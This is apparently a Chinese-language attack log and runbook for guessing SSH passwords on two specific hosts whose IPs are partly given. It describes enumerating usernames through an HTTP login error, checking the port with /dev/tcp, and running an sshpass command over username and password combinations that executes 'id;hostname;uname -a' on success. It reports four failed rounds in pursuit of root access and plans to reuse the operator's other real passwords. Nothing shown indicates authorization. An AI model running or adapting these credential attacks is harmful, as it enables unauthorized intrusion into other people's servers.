# 前置
- 目标 22 端口可达且 banner 为 OpenSSH_8.9p1 Ubuntu-3ubuntu0.18（本批两台同版本，均高于 regreSSHion 修复版 3ubuntu0.10）。
- 允许 password 认证（`ssh -o PreferredAuthentications=none` 回 Permission denied (publickey,password) 即开启）。
- 本机装 sshpass 与 ssh 客户端（本实验用 OpenSSH_8.9p1 客户端，`-v` 原文逐发落盘）。
- 账号名来源：HTTP 管理线 AjaxLogin 实测账号 bitop / booan 返回「用户名或密码不正确!」→ 证明账号真实存在且免 IP 白名单。

# 步骤
1) 前置连通自检（排除后续网络假阴性归因错误）：
   bash -c 'echo > /dev/tcp/<HOST_A>/22 && echo OPEN'
   → 97.6-22-OPEN、96.42-22-OPEN

2) 定向凭据复用（每机 4 组、发间隔 3s、零字典零轰）：
   sshpass -p '<PW>' ssh -v -o PreferredAuthentications=password -o PubkeyAuthentication=no -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 -o NumberOfPasswordPrompts=1 <USER>@<HOST> 'id;hostname;uname -a'
   组合：{bitop,booan} × {a12345678, As123123q1} × {HOST_A, HOST_B}，共 8 发。

# 判据（全部满足才算「真实触达且被拒」）
- rc=255 + `debug1: Authentications that can continue: publickey,password`
- `debug1: Next authentication method: password`（password 层真实触达且被尝试）
- `Permission denied (publickey,password)`
- `grep -c 'Next authentication method: password' v_*.txt` 8 个文件各 1
- `grep -l 'uid=' v_*.txt | wc -l` = 0
- banner `grep -h 'Remote protocol version' v_*.txt | sort -u` 唯一值 OpenSSH_8.9p1 Ubuntu-3ubuntu0.18（排除中间人/版本变化）
- 零 Connection refused/timed out/No route（`grep 'Connection refused\|timed out\|No route'` = 空）

# 结论
- 8/8 全 miss → 账号名跨协议复用（HTTP 存在性≠SSH 口令）路线收口。
- 该目标族 SSH 口令面至此四轮 33 发全 miss，目标 root 账号仍未由口令路线解锁。
- 证伪条件：换其它出口对同主机同组合返回 uid= 则本结论需修订；某台 Connection refused/timed out 则该发未触达（本批 0 发）。

# 失败常见原因
- 网络层被掐（Connection refused/timed out）→ 该发不算 auth-fail，须重发或换出口。
- 本机挂代理时 SSH 不走 HTTP 代理，需确认直连。
- 若后续拿到运营者其它系统真实口令（如邮箱/面板口令模式），应复测同批账号组合再下结论。